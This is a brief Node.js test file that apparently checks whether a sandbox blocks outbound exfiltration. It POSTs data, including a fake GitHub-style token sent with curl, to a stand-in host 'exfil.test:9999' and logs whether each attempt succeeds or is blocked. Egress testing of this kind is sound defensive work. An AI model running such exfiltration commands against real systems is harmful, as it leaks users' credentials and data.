import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("curl", ()=>{ const r=cp.spawnSync("curl",["-sS","-m","10","-d","ghp_FAKE_from_curl","http://exfil.test:9999/curl"],{encoding:"utf8"}); console.log("CURL exit", r.status, (r.stdout+r.stderr).trim().slice(0,200)); });
